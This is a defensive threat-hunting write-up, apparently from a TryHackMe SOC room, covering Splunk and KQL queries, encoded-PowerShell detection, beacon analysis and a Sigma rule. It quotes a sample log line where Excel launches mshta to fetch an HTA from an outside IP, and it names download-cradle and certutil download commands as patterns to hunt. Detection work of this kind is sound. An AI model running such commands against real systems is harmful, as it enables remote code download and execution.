---
title: "TryHackMe — Splunk & SIEM Basics: High-Signal Threat Hunting Queries"
description: "Structuring fast Splunk SPL queries to baseline normal host processes, spot encoded PowerShell, and correlate outbound beaconing."
pubDate: "2024-04-27"
slug: "thm-soc-l1-splunk-basics-and-kql-hunting"
category: "Forensics"
series: "tryhackme"
seriesOrder: 15
difficulty: "Beginner"
tags: ["tryhackme","blue-team","threat-hunting","windows-logs","sigma"]
officialUrl: "https://tryhackme.com/p/LiliaKawaii"
featured: false
comments: true
readingTime: 5
---

Typing `index=* "powershell"` into a SIEM during a TryHackMe SOC L1 room is the fastest way to freeze your browser tab while Splunk decompresses gigabytes of benign IT automation. High-signal threat hunting is less about clever regex and more about respecting how inverted indexes prune data before the first pipe—then isolating attacker mechanics like Office-to-LOLBin process trees, UTF-16LE encoded commands, and periodic network callbacks.

![Suisei Intro](/assets/images/picoctf/suisei-9.gif)

---

## How Splunk TSIDX Pruning Controls Hunt Latency

Before writing detection logic, look at what Splunk actually executes across its search pipeline:

```text
[1] Base Search (before first '|')
    index=botsv3 sourcetype=... EventCode=1 earliest=-24h
       │  TSIDX inverted index skips ~99% of raw journal.gz buckets
       ▼
[2] Streaming Pipes (eval, where, rex)
       │  Runs per matching event on indexers without global state
       ▼
[3] Transforming Pipes (stats, streamstats, table, sort)
          Reduces millions of rows into analyst-ready aggregates
```

Every token before the first `|`—explicit `index=`, `sourcetype=`, `earliest=`/`latest=`, and indexed integer/string fields like `EventCode=1` or `EventCode=4688`—lets Splunk check compact `.tsidx` keyword indexes instead of decompressing raw `journal.gz` slices. By contrast, leading wildcards (`*powershell*`) or `index=*` force broad disk scans across unrelated Linux auth, DNS, and firewall buckets.

Watch out for a classic SPL gotcha right after that first pipe: **`search` is case-insensitive, while `where` and `match()` are case-sensitive**. Filtering `where Image="C:\Windows\System32\cmd.exe"` silently drops `CMD.EXE` or `Cmd.exe` unless you normalize fields with `lower()` first. Similarly, check whether your ingestion pipeline uses `XmlWinEventLog` (structured XML attributes extracted cleanly at search time) or legacy multiline `WinEventLog:Security`, where `Message` text formatting varies across Windows Server locales and breaks brittle regexes.

---

## Process Lineage Hunting and Telemetry Blind Spots

Malicious stage-one payloads inherit telltale parent-child relationships when macros, ISO attachments, or phishing documents launch living-off-the-land binaries (LOLBins). Aggregating by `(host, User, parent, child)` collapses repetitive noise while exposing every distinct `CommandLine`:

```spl
index=botsv3 sourcetype="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
| eval parent=lower(ParentImage), child=lower(Image)
| where match(parent, "\\(winword|excel|powerpnt|outlook|acrord32)\.exe$")
  AND match(child, "\\(cmd|powershell|pwsh|wscript|cscript|mshta|rundll32|certutil)\.exe$")
| stats count earliest(_time) as first_seen values(CommandLine) as cmdlines by host, User, parent, child
| convert ctime(first_seen)
```

Lab compromise telemetry makes the outlier obvious right away:

```text
host          User            parent                         child                        count  cmdlines
WS-FIN-04     CORP\j.tanaka   C:\...\Office16\EXCEL.EXE      C:\...\System32\mshta.exe    1      mshta.exe http://198.51.100.42:8080/update.hta
```

Two real-world edge cases matter here. First, Windows Security **Event ID 4688** records `New_Process_Name` by default, yet `Process_Command_Line` remains blank unless Group Policy enables **"Include command line in process creation events"**—unlike Sysmon Event ID 1, which captures `CommandLine` and `Hashes` natively. Second, attackers bypass naive parent checks via **COM object activation** or **PPID spoofing**, causing `powershell.exe` to appear under `svchost.exe -k DcomLaunch` or `explorer.exe` instead of `excel.exe`. Never rely solely on Office-parent hunts; pair them with command-line anomalies, signed-binary abuse (`certutil.exe -urlcache -split -f`, `bitsadmin.exe`), and outbound connection correlation.

Also pay attention to aggregation hygiene: using `stats values(CommandLine)` grouped by `(host, User, parent, child)` collapses a noisy loop of 500 identical macro spawns into a single row while still retaining every unique argument string. Running raw `table` without `stats` during an active incident buries the real alert under repetitive background tasks.

---

## Catching Encoded PowerShell and Flag Abbreviations

PowerShell's CLI parser accepts any unambiguous prefix of `-EncodedCommand` (`-e`, `-ec`, `-en`, `-enc`, `-encoded`) with either `-` or `/` prefixes, and defenders frequently miss payloads padded with backticks (`` ` ``) or abnormally long one-liners:

```spl
index=windows (sourcetype="WinEventLog:Security" EventCode=4688) OR (sourcetype="*Sysmon*" EventCode=1)
| eval cmd=coalesce(CommandLine, Process_Command_Line), proc=lower(coalesce(Image, New_Process_Name))
| where match(proc, "\\(powershell|pwsh)\.exe$")
| eval cmd_len=len(cmd)
| where match(cmd, "(?i)\s[-/](e|ec|enc|encodedcommand)\s+[A-Za-z0-9+/=]{20,}") OR cmd_len > 450
| rex field=cmd "(?i)\s[-/](?:e|ec|enc|encodedcommand)\s+(?<b64_blob>[A-Za-z0-9+/=]{20,})"
| table _time, host, User, cmd_len, b64_blob, cmd
| sort - cmd_len
```

When inspecting `b64_blob`, remember PowerShell `-EncodedCommand` uses **UTF-16LE** encoding (visible as interleaved `0x00` null bytes if you decode it as ASCII). If the decoded stage-one payload turns out to be another wrapper—such as `IEX (New-Object Net.WebClient).DownloadString(...)` or a GZip-compressed `FromBase64String` memory stream—do not run it on your analyst workstation. Decode it offline in Python or CyberChef, then pivot on the extracted URL, IP, or file hash across DNS query logs (`EventCode=22` in Sysmon) and proxy logs to verify whether the downloader actually succeeded:

```bash
python3 -c 'import base64,sys; print(base64.b64decode(sys.argv[1]).decode("utf-16le"))' "<b64_blob>"
```

Watch out for one subtle bypass during triage: defenders who only alert on `powershell.exe` miss payloads executed via `pwsh.exe` (PowerShell 7+) or unmanaged PowerShell runners such as `msbuild.exe` and `installutil.exe` invoking `System.Management.Automation.dll` directly. Monitoring Sysmon **Event ID 7** (`ImageLoaded`) for `System.Management.Automation.ni.dll` inside non-shell processes catches those hostless runners even when `powershell.exe` never spawns.

---

## Measuring Periodic C2 Beacons and Translating to KQL

Endpoint process logs show execution, whereas proxy or firewall telemetry reveals steady outbound check-ins. Human browsing produces high-variance timestamps; an implant sleeping 60 seconds with 10% jitter yields tightly clustered inter-arrival deltas (`stdev(delta)` near a few seconds). Notice the `sort 0 src_ip, dest_ip, dest_port, _time` pipe before `streamstats`: Splunk returns search results newest-first by default, so forgetting ascending `_time` sorting flips every delta negative and ruins the variance calculation. Also beware of `sort` without `0`—default `sort` truncates results at 10,000 events, silently dropping beacons in busy proxy logs.

```spl
index=proxy action=allowed
| sort 0 src_ip, dest_ip, dest_port, _time
| streamstats current=f window=1 last(_time) as prev_time by src_ip, dest_ip, dest_port
| eval delta=_time - prev_time
| where isnotnull(delta) AND delta > 5
| stats count avg(delta) as avg_interval stdev(delta) as jitter by src_ip, dest_ip, dest_port
| where count > 20 AND jitter < (avg_interval * 0.2)
| sort jitter
```

If your team runs Microsoft Sentinel or Defender XDR alongside Splunk, the same process-lineage hunt translates cleanly to **KQL**. Notice how KQL separates `DeviceProcessEvents` from `DeviceNetworkEvents`—so correlating an encoded PowerShell launch with its first external `RemoteIP` within 60 seconds is straightforward using `join` or `DeviceId` time windows:

```kql
// KQL: Office/PDF parent spawning script interpreter or LOLBin
DeviceProcessEvents
| where Timestamp > ago(24h)
| where InitiatingProcessFileName in~ ("winword.exe", "excel.exe", "outlook.exe", "acrord32.exe")
| where FileName in~ ("cmd.exe", "powershell.exe", "pwsh.exe", "mshta.exe", "wscript.exe", "certutil.exe")
| summarize Hits = count(), Cmds = make_set(ProcessCommandLine, 5) by DeviceName, AccountName, InitiatingProcessFileName, FileName
| order by Hits asc
```

---

## Turning Verified Hunts into Tuned Sigma Rules

A hunt that stays in a private scratchpad evaporates when the shift ends. Once you baseline legitimate noise—for instance, a signed ERP add-in launching a specific helper script—codify the logic plus its exact exclusion filter in **Sigma**:

```yaml
title: Office Application Spawning Script Interpreter or LOLBin
status: experimental
logsource:
  category: process_creation
  product: windows
detection:
  selection_parent:
    ParentImage|endswith:
      - '\winword.exe'
      - '\excel.exe'
      - '\outlook.exe'
  selection_child:
    Image|endswith:
      - '\powershell.exe'
      - '\mshta.exe'
      - '\wscript.exe'
      - '\certutil.exe'
  filter_erp_addin:
    CommandLine|contains: 'C:\Program Files\VendorERP\Macros\sync.ps1'
  condition: selection_parent and selection_child and not filter_erp_addin
level: high
```

Run `sigma convert -t splunk` or `sigma convert -t kusto` in CI to keep Splunk and Sentinel rules synchronized from one version-controlled repository, and pair every alert with an L1 triage note covering parent binary hash verification and outbound connection correlation.

---

## Thanks for reading!

Happy hunting, stay sharp on your baselines — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/wah.gif)
